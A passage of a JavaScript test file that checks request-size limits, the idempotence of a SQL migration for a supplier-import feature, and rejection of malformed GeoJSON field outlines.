    assert.deepEqual(await counts(), was);
  });
  test('a body far over the limit is cut off, and the next request is served as usual', async () => {
    const r = await owner.post(CHECK, { text: 'x'.repeat(6 * 1024 * 1024) }).catch(() => null);
    assert.ok(r === null || r.status === 413, `got ${r?.status}`);
    assert.equal((await owner.post(CHECK, { text: csv('S,Farm,,,') })).status, 200);
  });
});

test('the migration adds one function, switches nothing on, and can run twice', async () => {
  const caps = () => all(`SELECT id, state, built, summary, limits_text, depends_on, credits FROM platform.capability ORDER BY id`);
  await state('planned', NEEDED);
  const was = await caps(); const plans = await all('SELECT * FROM platform.plan_capability ORDER BY 1, 2');
  const sql = await readFile(new URL('../../api/v1/db/sql/490_feat_supplier-import.sql', import.meta.url), 'utf8');
  await db.query(sql); await db.query(sql);
  assert.deepEqual(await caps(), was);
  assert.deepEqual(await all('SELECT * FROM platform.plan_capability ORDER BY 1, 2'), plans);
  assert.ok(!/platform\.|\bstate\b/i.test(sql.replace(/^--.*$/gm, '')), 'it does not touch the catalogue');
  const shape = (g) => one('SELECT farm.supplier_import_outline($1) IS NOT NULL AS ok', [g === null ? null : typeof g === 'string' ? g : JSON.stringify(g)]);
  assert.deepEqual(await shape(square(-93, 41)), { ok: true });
  for (const bad of [null, '', 'not json', '{"type":"Polygon"}', { type: 'Point', coordinates: [-93, 41] }, { type: 'Polygon', coordinates: [[[-93.5, 41.9], [-93.49, 41.91], [-93.49, 41.9], [-93.5, 41.91], [-93.5, 41.9]]] },
    square(443000, 4640000, 100), { type: 'Polygon', coordinates: [[[-93, 41], [-93, 41], [-93, 41], [-93, 41]]] }, { type: 'Polygon', coordinates: [[[-93, 41], [-92.9, 41], [-92.9, 41.1]]] }]) {
    assert.deepEqual(await shape(bad), { ok: false }, JSON.stringify(bad));
  }
});
